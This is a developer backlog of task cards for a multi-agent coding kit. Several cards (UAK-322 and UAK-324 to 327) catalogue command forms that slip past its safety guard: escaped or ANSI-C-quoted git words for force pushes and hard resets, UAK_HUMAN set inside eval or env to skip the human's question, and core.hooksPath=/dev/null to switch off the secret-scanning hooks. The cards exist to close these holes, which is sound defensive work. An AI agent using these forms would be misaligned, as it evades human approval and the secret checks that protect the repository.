- **Acceptance:** what was seen (run 47314924359, 2026-12-04): test_integrate_outside_truth.py (UAK-260's branch) took 141 s on Linux, 293 s on macOS and 314 s on Windows, while its timing file says `ci 179` and `windows 259`; `scripts/ci_timings.py --run 47314924359` asks to raise both. Raised, both lines pass 300 s, so a failure of this file is never run again, after: the file is split in two by its cases: the new file test_integrate_outside_rows.py takes the cases that build the boards of `TABLE`, `NAMED` and `OTHER`, the old one keeps the rest (the hand-in names each case, where it went, and its seconds on macOS and Windows), each file measured under 240 s on every system of one CI run, each with its own timing file from that run. A case that still cannot fit runs its boards on Linux and prints a counted SKIP with its reason elsewhere, as `WINDOWS_BOARDS` does today. No row, cell or assertion is dropped: each file prints the boards it ran on that system, and on Linux their union is every board of today, what must not change: the cases and their assertions (moved, not edited: the hand-in shows the move as a diff that only moves lines); UAK-287's rows and UAK-310's PROTOCOL.md lines are where those tasks put them
- **Tests:** the_refusal_prints_the_humans_whole_command, verdicts_and_first_words_are_unchanged, protocol_matches_the_engine_for_review_without_approval
- **Verify:** `python3 kit/.uak/tests/test_integrate_outside_truth.py && python3 kit/.uak/tests/test_integrate_outside_rows.py`
- **Next step:** `TESTS`, `TABLE`, `NAMED_BOARDS`, `OTHER_BOARDS` and `WINDOWS_BOARDS` in test_integrate_outside_truth.py (on main after UAK-287)

## UAK-317 · The "needs a human" card shows the way-out command on its own line and copies that

- **Type:** bug
- **Priority:** P1
- **Estimate:** 3 h
- **Depends on:** UAK-261
- **Paths:** pages/dash/js-06-summary-blocks.js, pages/dash/css-summary.css, kit/.uak/bin/lib/dash.html, kit/.uak/tests/test_dash_needs_way_out.py, kit/.uak/tests/timings/test_dash_needs_way_out.txt
- **Reads:** kit/.uak/bin/lib/dash.py, pages/dash/js-03-helpers.js, pages/dash/ORDER, scripts/gen_pages.py, web/DESIGN.md
- **Test-First:** yes
- **Acceptance:** what was seen (review of UAK-261, 2026-12-04; read on main): each entry of the "needs a human" list prints the reason, with the command that resolves it, inside one paragraph of text, and its copy button copies the status command of the task (`needsBlock` in pages/dash/js-06-summary-blocks.js), not that command. A person in the middle of an event copies the wrong line, after: an entry whose reason carries a way-out command (the marked command UAK-261 adds to the gate's reasons) shows the reason in words and, under it, that command alone in the copy box; the button copies exactly that command. An entry with no command keeps the status command it copies today. The look follows the design chain: the recipe row of web/DESIGN.md, screenshots in `.uak-shots/UAK-317/` at the seven widths, a SHIP from `design-critic`, tested in Chromium (Playwright) and under node: an entry with a command, one without, one whose command is long (it wraps, never overflows at 320 px), and a reason holding a second backtick span that is not the command; each copy writes to the clipboard what the box shows (the test reads the clipboard), and the copied command pasted into a shell runs the kit's command (the test runs it against a fixture board and reads its whole output), what must not change: the other blocks of the summary, the counts at the foot of the card, the Spanish page's words for the rest; dash.html is regenerated from its parts (`scripts/gen_pages.py --check` passes)
- **Tests:** the_way_out_command_is_its_own_line, copy_copies_the_way_out_command, an_entry_without_a_command_copies_status, a_long_command_wraps_at_320, the_copied_command_runs
- **Verify:** `python3 kit/.uak/tests/test_dash_needs_way_out.py && python3 scripts/gen_pages.py --check`
- **Next step:** `needsOfProject` (the `humanQueue(d).forEach` line) and `needsBlock` (its `copyBox(` call) in pages/dash/js-06-summary-blocks.js; how UAK-261 marks the command in a reason

## UAK-318 · `APITest.swift`, `UITest.kt` and `DBTest.java` are test files, and `uak loop` protects what `done` protects

- **Type:** bug
- **Priority:** P1
- **Estimate:** 2 h
- **Depends on:** none
- **Paths:** kit/.uak/bin/lib/tests.sh#TF_PROTECT, kit/.uak/bin/loop#protect, kit/.uak/tests/test_test_names_acronyms.py, kit/.uak/tests/timings/test_test_names_acronyms.txt
- **Reads:** kit/.uak/bin/lib/done.sh, kit/.uak/tests/test_swift_tests.py
- **Test-First:** yes
- **Acceptance:** what was seen (review of UAK-297, 2026-12-04; read on main): `TF_PROTECT` matches `[a-z0-9]Tests?\.(swift|java|kt)$`, so a test file whose name ends in an acronym before `Test` (`APITest.swift`, `UITest.kt`, `DBTest.java`, `IOTest.swift`) is not a test file: "Tests only grow" does not guard it and the red check does not look in it (read kit/.uak/bin/red). kit/.uak/bin/loop keeps its own shorter copy of the pattern (`protect`), with no Swift, Java or Kotlin names at all, so a loop can edit those tests freely (review of UAK-256), after: the pattern reads `[A-Za-z0-9]Tests?\.(swift|java|kt)$`; `loop` uses `TF_PROTECT` from lib/tests.sh, not a copy. A table in the test gives, for each name (the four above, `FooTest.swift`, `FooTests.swift`, `Tests/Foo.swift`, `Test.swift`, `Contest.swift`, `ABTesting.swift`, `src/main/java/LoadTest.java`), whether `done` and `loop` treat it as a test file, and both agree on every row, what must not change: every name test_swift_tests.py lists keeps its answer; the skip rules (`TF_SWIFT_SKIP`) are not touched
- **Tests:** acronym_test_names_are_test_files, loop_and_done_protect_the_same_files, the_old_names_keep_their_answers
- **Verify:** `python3 kit/.uak/tests/test_test_names_acronyms.py && python3 kit/.uak/tests/test_swift_tests.py`
- **Next step:** `TF_PROTECT` (line 10 of kit/.uak/bin/lib/tests.sh) and `protect=` (line 19 of kit/.uak/bin/loop)

## UAK-319 · The owners check of a plan reads each path once, not once per pair

- **Type:** improvement
- **Priority:** P2
- **Estimate:** 3 h
- **Depends on:** UAK-268
- **Paths:** kit/.uak/bin/lib/backlog.sh#owner_conflicts, kit/.uak/bin/lib/lint.sh#lint_design,#lint_paths_hint, kit/.uak/tests/test_owner_conflicts_once.py, kit/.uak/tests/timings/test_owner_conflicts_once.txt
- **Reads:** kit/.uak/bin/lib/plan.sh, kit/.uak/tests/test_lint_paths_hint.py
- **Test-First:** yes
- **Acceptance:** what was seen (review of UAK-268, 2026-12-04): with 40 tasks and as many OWNERS.md rows, `owner_conflicts` (kit/.uak/bin/lib/backlog.sh) runs `normalize_paths` and `overlaps` for every pair, 4,873 extra programs for one `uak lint` or `plan --check`; on Git Bash each program costs tens of milliseconds, so a team's first plan waits minutes. `lint_design` and `lint_paths_hint` call `task_field` once per task, after: `owner_conflicts` normalizes each task's Paths and each owner pattern once and decides every pair in one awk (the overlap rule read from `overlaps`, as `plan_waits_readback` does); `lint_design` and `lint_paths_hint` read every task's fields in one pass. The test counts the programs `uak lint` starts on a backlog of 40 tasks and 40 owner rows: at most 60 more than on an empty backlog, and its output is byte for byte the old one on the same backlog (the old function is kept in the test as the reference), what must not change: every warning, its words and its order; the cases of test_lint_paths_hint.py and UAK-268's test pass unchanged
- **Tests:** owner_conflicts_reads_each_path_once, the_lint_output_is_the_same, forty_tasks_start_few_programs
- **Verify:** `python3 kit/.uak/tests/test_owner_conflicts_once.py && python3 kit/.uak/tests/test_lint_paths_hint.py`
- **Next step:** the `for id in $ids` loop of `owner_conflicts`; `plan_waits_readback` in kit/.uak/bin/lib/plan.sh (read it: it reads the overlap rule from backlog.sh once)

## UAK-320 · Metrics, the dashboard's data and garden show lessons through the shared cleaner

- **Type:** bug
- **Priority:** P1
- **Estimate:** 2 h
- **Depends on:** UAK-313
- **Paths:** kit/.uak/bin/lib/metrics.py#load,#render_trend, kit/.uak/bin/lib/dash.py#build, kit/.uak/bin/garden, kit/.uak/tests/test_lessons_shown_clean.py, kit/.uak/tests/timings/test_lessons_shown_clean.txt
- **Reads:** kit/.uak/bin/lib/untrusted.py, kit/.uak/bin/lib/untrusted.sh, kit/.uak/bin/metrics, kit/.uak/tests/test_metrics.py
- **Test-First:** yes
- **Acceptance:** what was seen (review of UAK-300, 2026-12-04; read on main): the trend of the metrics command prints a lesson's task field raw (`render_trend`; ESC and BEL reach the terminal), garden prints a lesson's text raw (its section "LESSONS whose paths are gone"), and dash.py (`build`) and metrics.py (`load`) read lessons with no clean and no cap, after: metrics.py `load` cleans every lesson field with `clean` of untrusted.py (1,000 characters), so `render_trend` and the JSON carry cleaned text; dash.py `build` does the same for its lessons; garden cleans each lesson's text with `uak_clean` (160 characters, as its cut does today). A lesson planted by hand with ESC, BEL, a bidi control, U+2028 and invalid bytes shows `?` in their place in the trend, in `--json`, in garden's report and in the dashboard's data, and the test reads the whole output of each, what must not change: the cases of test_metrics.py pass unchanged; plain ASCII lessons print byte for byte as today
- **Tests:** metrics_trend_prints_the_cleaned_task, metrics_json_carries_cleaned_lessons, garden_prints_the_cleaned_lesson, the_dashboard_data_holds_cleaned_lessons
- **Verify:** `python3 kit/.uak/tests/test_lessons_shown_clean.py && python3 kit/.uak/tests/test_metrics.py`
- **Next step:** the `lessons[int(p[0])] = …` line of `load` in kit/.uak/bin/lib/metrics.py; the lessons loop of `build` in kit/.uak/bin/lib/dash.py; section 3 of kit/.uak/bin/garden

## Left for later

- `integrate` and `cancel` closing the window `up` opened (I.1): `integrate_mutate` is held by UAK-260, UAK-287 and UAK-289; UAK-312 closes them from `up`, which is enough for a team. `doctor`'s warning is held by UAK-255 and UAK-290.
- Moving `land_clean` (UAK-276), trailers.sh's `clean` (UAK-247) and the identity's rule (core.sh, held by UAK-275 and UAK-299) to the shared cleaner: none is on main or free yet; UAK-313 lists each in `CLEAN_COPIES` so the lint keeps new copies out meanwhile.
- `uak status` writes to claims on its first call after a hand-in (I.10): the read runs the deadline reconcile (`tick`) by design; what it wrote needs a diagnosis before a change, and a wrong change here breaks leases for every team. `timeline` leaving `__pycache__` goes with it.
- "Tests only grow" reads data rows of a new test file as skips (I.18): it needs a decision on what a sanctioned table of skip words looks like; until then a human `allow` works.
- The widths of UAK-257 (I.3), the Spanish words of the clock's refusal and POSIX zones at intake (I.6, I.21; `clock` and setup.py are held by UAK-296), and the setup page's `doctor` findings in English: wording and page work after UAK-296, through the design chain.
- `merge --wait` edges (I.14, I.20: MERGE_HUMAN and MERGE_RETURNED ending the wait, MERGE_BUSY, the hand-in note relayed, an unreadable PROJECT.md, the MCP tool reaching it): the wait works for the cases teams meet; each is a case of its own for v7.1.
- The guard blocking reads of credential paths from any Bash command (I.15): `check_bash` is held by UAK-248, UAK-270 and UAK-295, and it is a security design for `security-reviewer`, not a closing task.
- Windows traps for authors in the agent instructions (I.16): `kit/AGENTS.md` is held by UAK-249 and UAK-310, and its 100-line budget is nearly spent; a CONTRIBUTING.md section after UAK-311.
- UAK-256's remaining edges (I.8: the bare XCTAssert declared right-red, SwiftUI `.disabled(`, `Tests/` capital protecting csproj and fixtures, Xcode helper files) and Swift's `fit(`/`pending(` (I.17): each needs a decision on what a test file is; UAK-318 fixes the names and the loop's copy only.
- Where a landing's reason is recorded on claims (I.5): UAK-287's, which already holds the record of a human's integrate.
- The smoke saying "coordination verified" when it left tests out (I.7): it runs only in the kit's own repository; after UAK-267, which holds `smoke`.
- An old-format subagent lock met during an update mid-session (I.4): after UAK-291 lands the new format.
- A merge on the forge outside the gate leaves `known-files.txt` stale on main until someone regenerates it (UAK-311): `land` could run the command; a decision about `land`, after UAK-276.
## UAK-321 · The Windows tests that time out stop failing other people's pull requests

- **Type:** bug
- **Priority:** P0
- **Estimate:** 3 h
- **Depends on:** -
- **Paths:** kit/.uak/tests/test_dashboard_profiles.py, kit/.uak/tests/test_setup_prepare.py, kit/.uak/tests/test_dashboard_ask.py, kit/.uak/tests/test_merge_commit_field.py, kit/.uak/tests/timings/test_dashboard_profiles.txt, kit/.uak/tests/timings/test_setup_prepare.txt, kit/.uak/tests/timings/test_dashboard_ask.txt, kit/.uak/tests/timings/test_merge_commit_field.txt
- **Reads:** kit/.uak/tests/test_hack.py, scripts/ci_timings.py
- **Test-First:** no
- **Acceptance:** what was seen (CI of 2026-12-04, Windows only): `live_url_link_is_shown_when_set` (test_dashboard_profiles), `schedule_form_writes_freeze_epoch` (test_setup_prepare) and a case of test_dashboard_ask end in `TimeoutError: timed out`, twice in a row, in at least six runs of branches that do not touch them; `first_naming_commit_wins_in_a_long_history` and `forge_subject_found_in_long_history` (test_merge_commit_field) pass their 240 s bound on the record step in two runs of main, after: the cause of each is named from the job logs (a server that is asked before it listens, a fixed wait, a history larger than the case needs) and removed in the test: a wait asks until the server answers within a stated bound, and the long history is as long as the case needs and no longer. No case is deleted, skipped or given a longer bound without a measurement that says why, what must not change: every assertion of the four files; on Linux and macOS each file takes no longer than today, proof: each of the four files passes on Windows in three CI runs of the task's branch in a row; the timing files carry the measured values
- **Tests:** none
- **Verify:** `python3 kit/.uak/tests/test_dashboard_profiles.py && python3 kit/.uak/tests/test_setup_prepare.py && python3 kit/.uak/tests/test_dashboard_ask.py && python3 kit/.uak/tests/test_merge_commit_field.py`
- **Next step:** the failing lines of jobs 145312445670 (run 47408640665) and of run 47399773602's `windows (4)` and `windows (15)`

## UAK-322 · The guard reads the commit and the pull request command as the shell does

- **Type:** bug
- **Priority:** P0
- **Estimate:** 2 h
- **Depends on:** UAK-248, UAK-295
- **Paths:** kit/.uak/bin/guard#check_bash, kit/.uak/tests/test_guard_ai_trailer_words.py, kit/.uak/tests/timings/test_guard_ai_trailer_words.txt
- **Reads:** kit/.uak/bin/guard, kit/.uak/tests/test_guard_ai_trailer.py
- **Test-First:** yes
- **Acceptance:** what was seen (review of UAK-248): the check for an AI line looks for `git commit` and `gh pr create` in the raw command, so a command word written with empty quotes or a backslash inside it (the words git, commit, gh, pr, create, edit) is not read and the AI line passes; the rest of the guard already reads those words as the shell does. A pull request body has no second check. A command over 2 MiB is allowed with no line, after: the check decides on the command words as the shell reads them (quotes and backslashes removed), for every form UAK-248's test refuses; a command too long to read is refused with one line that says so and what to do, what must not change: every case of test_guard_ai_trailer.py; an honest command that only mentions the words is allowed; the time bounds of UAK-248
- **Tests:** a_quoted_or_escaped_command_word_is_still_read, a_command_too_long_to_read_is_refused_with_a_line, honest_commands_still_pass
- **Verify:** `python3 kit/.uak/tests/test_guard_ai_trailer_words.py && python3 kit/.uak/tests/test_guard_ai_trailer.py`
- **Next step:** where `check_bash` decides that the command is a commit or a pull request, before it reads the message (the reader UAK-248 adds is only read, not changed)

## UAK-323 · No gate reason carries text from outside as it came

- **Type:** bug
- **Priority:** P1
- **Estimate:** 3 h
- **Depends on:** UAK-261, UAK-311
- **Paths:** kit/.uak/bin/lib/review-merge.sh#rm_gate_scope,#rm_genlib_scope,#rm_genlib_guard,#rm_generated_check,#rm_ci_commit,#rm_region_check,#new:rm_reason_text, kit/.uak/tests/test_gate_reasons_outside_text.py, kit/.uak/tests/timings/test_gate_reasons_outside_text.txt
- **Reads:** kit/.uak/bin/lib/review-merge.sh#rm_gate_log, kit/.uak/tests/test_gate_reasons_way_out.py
- **Test-First:** yes
- **Acceptance:** what was seen (UAK-261, round 4): `rm_gate_log` cleans a copied log line, but these reasons still put text an agent controls into the reason as it came: a file name (`rm_gate_scope`, `rm_genlib_scope`, `rm_genlib_guard`, `rm_generated_check`), a check's name (`rm_ci_commit`) and a table's row key (`rm_region_check`). A name that spells one plain kit command between two backticks is shown whole on the human's card, after: one function, `rm_reason_text`, cleans each such text the way `rm_gate_log` cleans a line (backticks to quotes, control bytes to a space, the log note's opening neutralised), and each of the six functions passes its outside text through it, what must not change: for a name with none of those characters every reason is byte for byte main's; the cases of test_gate_reasons_way_out.py
- **Tests:** a_file_name_with_a_backtick_pair_marks_nothing, a_check_name_with_a_backtick_pair_marks_nothing, an_ordinary_name_gives_mains_reason
- **Verify:** `python3 kit/.uak/tests/test_gate_reasons_outside_text.py && python3 kit/.uak/tests/test_gate_reasons_way_out.py`
- **Next step:** each `RM_REASON=` of the six functions that holds a variable read from the candidate

## Left for later

- `uak skill remove` for the skills the installer places itself (UAK-269 keeps only external skills out): the line that places them is outside every region of `install.sh`, a file the gate sends to the human.
- `rm_regenerate`'s file names: UAK-311 holds that function and rewrites it.

## UAK-324 · On macOS the guard lets pass a pull request command word written with empty quotes and a backslash (g''h pr c\reate) that carries an AI line: test_guard_ai_trailer_words fails there (follow-up of UAK-322)

- **Type:** follow-up
- **Priority:** P1
- **Depends on:** UAK-322
- **Follow-up of:** UAK-322
- **Paths:** kit/.uak/bin/guard#check_bash, kit/.uak/tests/test_guard_ai_trailer_words.py, kit/.uak/tests/timings/test_guard_ai_trailer_words.txt
- **Freeze-Allowed:** no
- **Acceptance:**
  - On macOS the guard lets pass a pull request command word written with empty quotes and a backslash (g''h pr c\reate) that carries an AI line: test_guard_ai_trailer_words fails there
- **Verify:** `python3 kit/.uak/tests/test_guard_ai_trailer_words.py && python3 kit/.uak/tests/test_guard_ai_trailer.py`
## UAK-325 · One reading of the command words for every refusal of the guard

- **Type:** bug
- **Priority:** P0
- **Estimate:** 4 h
- **Depends on:** -
- **Paths:** kit/.uak/bin/guard#check_bash,#new:shell_words, kit/.uak/tests/test_guard_command_words.py, kit/.uak/tests/timings/test_guard_command_words.txt
- **Reads:** kit/.uak/bin/guard#norm_cmd,#rule_segments,#push_dynamic,#runs_code, kit/.uak/tests/test_guard_ai_trailer_words.py, kit/.uak/tests/test_guard_substitution.py, kit/.uak/tests/test_hack.py
- **Test-First:** yes
- **Acceptance:** what was seen (follow-ups 74 and 91; played again on 2026-12-06 on main 440a664, through `guard bash claude` with the payload on stdin in a throwaway Git folder, once as Linux reads it and once with `UAK_TEST_SHORT=0`, the path macOS takes because bash 3.2 sets `SHORT=0`; both gave the same answers): allowed, though each is a refused action: a force push whose command word is the word git with a backslash inside, the same with the backslash inside the word push, and inside `--force`; `git reset --hard`, `git branch -D` and `git worktree remove --force` with the word git or the subcommand written with a backslash inside (only the worktree rule reads backslash-free words today, UAK-270); the word git in ANSI-C quoting (a dollar sign, then the word in single quotes) before `worktree remove --force` and before `reset --hard`; the same quoting with a hex escape for its first letter before `push -f`; a variable as the command word (`G=git; $G push -f …`); the word git with a backslash and the letter t at its end as the payload carries it (the shell reads git); and `bash -c '…'` around a force push with the backslash form. Refused today, and they stay refused: the plain forms, empty quotes inside a word, `command git …`, `/usr/bin/git …`, a backslash before the whole word, after: one function, `shell_words`, gives the words of a segment as the shell reads them: a backslash outside single quotes keeps only the next character, single and double quotes go, ANSI-C quoting is decoded (`\xHH`, `\NNN` octal, `\uHHHH` and `\UHHHHHHHH` as UTF-8, `\t`, `\n`, `\e`, `\'`, `\\`), and the payload's `\t` is read as the letters a shell reads. Every refusal of `check_bash` that names a git word reads that one result: force push and mirror, remote branch delete, push to the base or to claims, `reset --hard`, `clean -f`, `branch -D`, `--no-verify`, `worktree remove --force`, and the UAK-322 reading of commit and pull request words (its own stripping is replaced by the shared one, with every case of test_guard_ai_trailer_words.py unchanged). No rule keeps a private copy, a segment whose command word is dynamic (a variable, `${…}`, a substitution, a backtick) and that holds one of the refused pairs among its words (push with a force flag, reset with `--hard`, branch with `-D`, worktree remove with a force flag, clean with `-f`) is treated as the dynamic push is today: the person is asked in Claude Code, refused in a harness that cannot ask, with the reason; a dynamic word with none of those pairs (`$EDITOR f`, `"$PYTHON" -m pytest`) passes as today, the portable path: on bash 3.2 (macOS) and past `SHORT`, `shell_words` runs one awk that never puts a backslash in the replacement of a `gsub` (BSD awk keeps two backslashes there where gawk and mawk write one, as UAK-324 found); the test runs every row twice, as Linux reads it and with `UAK_TEST_SHORT=0`, and the file must pass on the macOS job: a pull request runs no macOS job, so the hand-in shows a run of the branch with the label `ci-full` (or a manual run) whose macOS job ran this file green, what must not change: every case of the test_guard_*.py files; an honest command that only mentions the words passes (`git commit -m "fix: push -d flag parsing"`, `rg 'git push --force' docs`, a heredoc body with a quoted delimiter, `echo` of the word git with a backslash inside); the time bounds of the existing guard tests, and a 300-line heredoc stays under the hook's 5 s on the Windows job (the hand-in shows the timing line)
- **Tests:** an_escaped_command_word_is_refused_by_every_rule, ansi_c_quoting_is_read_as_the_shell_reads_it, a_dynamic_command_word_with_a_refused_pair_is_asked, text_run_by_bash_c_is_read_the_same_way, the_portable_path_gives_the_same_words, honest_commands_still_pass
- **Verify:** `python3 kit/.uak/tests/test_guard_command_words.py && python3 kit/.uak/tests/test_guard_ai_trailer_words.py && python3 kit/.uak/tests/test_guard_substitution.py`
- **Next step:** the `ws=$s; case "$ws" in *\\*) ws=${ws//\\/}` line of the worktree rule and the `ctw=` lines of UAK-322 in `check_bash`: both become calls of `shell_words`

## UAK-326 · Every form that sets UAK_HUMAN, UAK_KEEP_AI_LINE, UAK_DIRECT_MAIN or the clock is read

- **Type:** bug
- **Priority:** P0
- **Estimate:** 3 h
- **Depends on:** UAK-325
- **Paths:** kit/.uak/bin/guard#assigns,#check_bash, kit/.uak/tests/test_guard_assign_forms.py, kit/.uak/tests/timings/test_guard_assign_forms.txt
- **Reads:** kit/.uak/bin/guard#ask_human, kit/.uak/tests/test_guard_human_words.py, kit/.uak/tests/test_guard_substitution.py
- **Test-First:** yes
- **Acceptance:** what was seen (follow-ups 84 and 86; played again on 2026-12-06 on main 440a664, as in UAK-325, both paths): a command that sets `UAK_HUMAN` passes with no question when the setting is inside `eval '…'`, after `env -u NAME`, inside `{ …; }`, after `if …; then`, after `do`, after a leading `!`, after `xargs env`, after `nice env`, and when the name is written with a backslash inside after `env` or `export`; `UAK_KEEP_AI_LINE` passes inside `eval` and after `env -u NAME`; `UAK_DIRECT_MAIN` passes inside `{ …; }` before a commit and inside `eval`; `UAK_NOW` passes inside `{ …; }`. Only the plain prefix, `env NAME=…`, `export` and `bash -c` are read today. And `grep -c` of the name followed by `=` in a file is asked as if it set it, after: `assigns` reads the words of UAK-325's `shell_words`, and a segment sets NAME when an assignment to NAME comes before its command word after any of: the reserved words and marks `{`, `(`, `!`, `if`, `then`, `elif`, `else`, `do`, `while`, `until`, `time`; `env` with any of its options and their values (`-u NAME`, `-C DIR`, `-i`, `-`, `-S STRING`, whose string is read as words); the prefix commands `nice`, `nohup`, `timeout`, `stdbuf`, `xargs`, `command`, `exec`, `builtin` with their options; or `export`, `declare -x`, `typeset -x`, `readonly`, `local` name it. Text run as code (`eval`, `bash -c`, `sh -c`, `ssh HOST`, `xargs sh -c`, a here-string into a shell) is read the same way, at most 3 levels deep as `bash -c` is today, the same reading for the five names: `UAK_HUMAN`, `UAK_KEEP_AI_LINE` and `UAK_DIRECT_MAIN` are asked in Claude Code and refused where nobody can be asked (the words of UAK-295 unchanged); `UAK_NOW` and `UAK_TEST_CLOCK` are refused as today, a name that is only an argument passes: `grep -c` and `rg` of the name with `=`, `echo` of it, a commit message that mentions it, the table of the test holds every form above for each of the five names, on both paths (as Linux reads it and with `UAK_TEST_SHORT=0`); it must pass on the macOS job (hand-in: a `ci-full` or manual run of the branch, as UAK-325), what must not change: every case of test_guard_human_words.py and test_guard_substitution.py
- **Tests:** every_setting_form_is_read_for_the_five_names, a_name_that_is_only_an_argument_passes, the_old_forms_answer_as_before, both_paths_give_the_same_answers
- **Verify:** `python3 kit/.uak/tests/test_guard_assign_forms.py && python3 kit/.uak/tests/test_guard_human_words.py`
- **Next step:** the pattern of `assigns` and its five callers in `check_bash` (the `UAK_KEEP_AI_LINE`, `UAK_DIRECT_MAIN`, `UAK_NOW`/`UAK_TEST_CLOCK` and `UAK_HUMAN` lines)

## UAK-327 · An agent cannot turn the kit's git hooks off for one command or for the clone

- **Type:** bug
- **Priority:** P1
- **Estimate:** 2 h
- **Depends on:** UAK-326
- **Paths:** kit/.uak/bin/guard#check_bash,#new:hooks_path_off, kit/.uak/tests/test_guard_hooks_path.py, kit/.uak/tests/timings/test_guard_hooks_path.txt
- **Reads:** kit/.uak/bin/doctor, kit/.uak/bin/wt, kit/.githooks/pre-push
- **Test-First:** yes
- **Acceptance:** what was seen (follow-up 86; played again on 2026-12-06 on main 440a664, as in UAK-325): `--no-verify` is refused ("skips the pre-commit secret scanner"), but these do the same and pass: `git -c core.hooksPath=/dev/null push origin feat/x`, the same before a commit, `git config core.hooksPath /dev/null`, `git --config-env=core.hooksPath=VAR push …`, and `GIT_CONFIG_COUNT=1 GIT_CONFIG_KEY_0=core.hooksPath GIT_CONFIG_VALUE_0=/dev/null git commit …`. With the hooks off, the secret scan, the AI-line check of commit-msg and pre-push's refusal of the base and claims branches do not run; only CI and the gate look later, after: `hooks_path_off` refuses, with one reason in the words of the `--no-verify` refusal and the way out (`bash .uak/bin/doctor --fix` puts the kit's hooks back), any of: `-c` of the key core.hooksPath in any letter case (git reads keys without case) with any value; `--config-env` of it; `git config` that sets, unsets, renames or replaces it (`--unset`, `--unset-all`, `--replace-all`, `--add`, `set`, `unset`, any scope option); and the environment forms `GIT_CONFIG_COUNT` with a `GIT_CONFIG_KEY_N` of it, or `GIT_CONFIG_PARAMETERS` naming it, set as UAK-326 reads a setting. The words are UAK-325's `shell_words`, what passes: reading it (`git config --get core.hooksPath`, `git config -l`); setting it to the kit's own folders, as `doctor --fix` and `wt` do (`.uak/githooks`, `.githooks`); a commit message that mentions it, not covered, said in the comment above `hooks_path_off` and in the hand-in: `GIT_CONFIG_GLOBAL` or `GIT_CONFIG_SYSTEM` pointing at another file, `include.path`, and a script file that runs git; the gate and CI stay the second look there, both paths of UAK-325 (as Linux reads it and with `UAK_TEST_SHORT=0`); the file passes on the macOS job (hand-in: a `ci-full` or manual run of the branch), what must not change: every case of the test_guard_*.py files
- **Tests:** a_hooks_path_override_is_refused, the_environment_forms_are_refused, the_kits_own_hooks_folder_passes, reading_the_setting_passes
- **Verify:** `python3 kit/.uak/tests/test_guard_hooks_path.py && python3 kit/.uak/tests/test_guard_command_words.py`
- **Next step:** the `--no-verify` rule of `check_bash`: the call of `hooks_path_off` goes next to it

## UAK-328 · The merge engine's other messages show text from outside through the one cleaner

- **Type:** bug
- **Priority:** P1
- **Estimate:** 3 h
- **Depends on:** UAK-306
- **Paths:** kit/.uak/bin/lib/review-merge.sh#rm_reason_text,#rm_gate_log,#rm_prepare_candidate,#rm_ci_required,#rm_genlib_claims,#rm_regenerate,#rm_regen_declared,#rm_train_ci, kit/.uak/tests/test_merge_messages_outside_text.py, kit/.uak/tests/timings/test_merge_messages_outside_text.txt
- **Reads:** kit/.uak/bin/lib/untrusted.sh, kit/.uak/bin/lib/github.sh#gh_unread, kit/.uak/tests/test_gate_reasons_outside_text.py, kit/.uak/tests/test_gate_reasons_way_out.py, kit/.uak/tests/test_merge_train.py
- **Test-First:** yes
- **Acceptance:** what was seen (follow-ups 98 and 99; read on main 440a664 on 2026-12-06): UAK-323 put six reasons through `rm_reason_text`, and these still print text from outside the kit as it came: the merge train's messages (`MERGE_WAIT … TRAIN:`, `TRAIN: candidate … is red`, `RM_TRAIN_WHY`) print `RM_CI_RED`, the names of the forge's checks, and `GH_UNREAD`, what the forge answered (lines 2611 to 2671 of `rm_train_ci`); `rm_ci_required` prints `GH_UNREAD` (line 872) and gh's stderr through `one_line | cut` only (line 879); `rm_regenerate` and `rm_regen_declared` print a generated file's name and its command, which come from the candidate's PROJECT.md, and the files its command left (`$gp`, `$cmd`, `$fresh`, `$changed`, `$other`; lines 1956 to 1984 and 2061 to 2080); `rm_genlib_claims` prints the page's name (lines 1185 and 1191). And `rm_reason_text`, `rm_gate_log` and the shown line of `rm_prepare_candidate` neutralise "(log: " only with its space, so a name that ends in "(log:" and that a reason puts before a space completes the kit's log marker, and the readers drop what follows up to the next ")", the way out included, after: each of these values is shown through `rm_reason_text` (the kit's one cleaner, lib/untrusted.sh, then a backtick to a quote); the three places neutralise "(log:" whatever follows it. The decisions are taken on the raw values, as today: the names `RM_TRAIN_FAILED` is built from, the re-run the train asks for, the regeneration's verdicts, and the job names given to gh stay raw (the test gives a check name with a backtick pair, an ESC byte and a trailing "(log:" and shows the candidate is still red, still re-run once, and that the message shows the cleaned name), what must not change: for a name with none of those characters every message is byte for byte main's (a table of every message above, before and after); the cases of test_gate_reasons_outside_text.py, test_gate_reasons_way_out.py and test_merge_train.py pass unchanged, the cleaner's awk runs on BSD awk: the file passes on the macOS job (hand-in: a `ci-full` or manual run of the branch), left out, with its line, in the hand-in: `LAND_WHY` of `land` (line 3062), which is not among the regions above
- **Tests:** train_messages_show_check_names_cleaned, forge_answers_are_shown_cleaned, generated_file_names_and_commands_are_cleaned, a_name_ending_in_the_log_marker_hides_nothing, the_verdicts_are_taken_on_the_raw_values, ordinary_names_give_mains_messages
- **Verify:** `python3 kit/.uak/tests/test_merge_messages_outside_text.py && python3 kit/.uak/tests/test_gate_reasons_outside_text.py && python3 kit/.uak/tests/test_merge_train.py`
- **Next step:** each `say "MERGE_WAIT $ID | TRAIN:` line of `rm_train_ci` that holds `$RM_CI_RED`, then the `sed 's/(log: /(log /g'` of `rm_reason_text`

## UAK-329 · The Codex files the kit installs are valid for today's Codex, and one command on a Codex computer proves they load

- **Type:** bug
- **Priority:** P1
- **Estimate:** 4 h
- **Depends on:** -
- **Paths:** scripts/gen_harness.py#TIERS,#codex, kit/.codex/agents/uak-runner.toml, kit/.codex/agents/uak-reviewer.toml, kit/.codex/agents/uak-scout.toml, kit/.codex/agents/uak-architect.toml, kit/.codex/agents/design-critic.toml, kit/.codex/agents/security-reviewer.toml, kit/.uak/settings/codex.sprint.toml, kit/.uak/settings/codex.marathon.toml, kit/.uak/bin/guard#tier_class, kit/.uak/docs/COSTS.md, kit/.uak/docs/ORCHESTRATION.md, scripts/codex_proof.py, scripts/codex_proof_steps/config.py, kit/.uak/tests/fixtures/codex-config.schema.json, kit/.uak/tests/test_codex_config_truth.py, kit/.uak/tests/timings/test_codex_config_truth.txt
- **Reads:** kit/.claude/agents/uak-reviewer.md, kit/.codex/hooks.json, install.sh, kit/.uak/bin/lib/planning.py, kit/.uak/bin/secret-scan, kit/.uak/tests/test_harness_commands.py, kit/.uak/tests/test_hack.py
- **Test-First:** yes
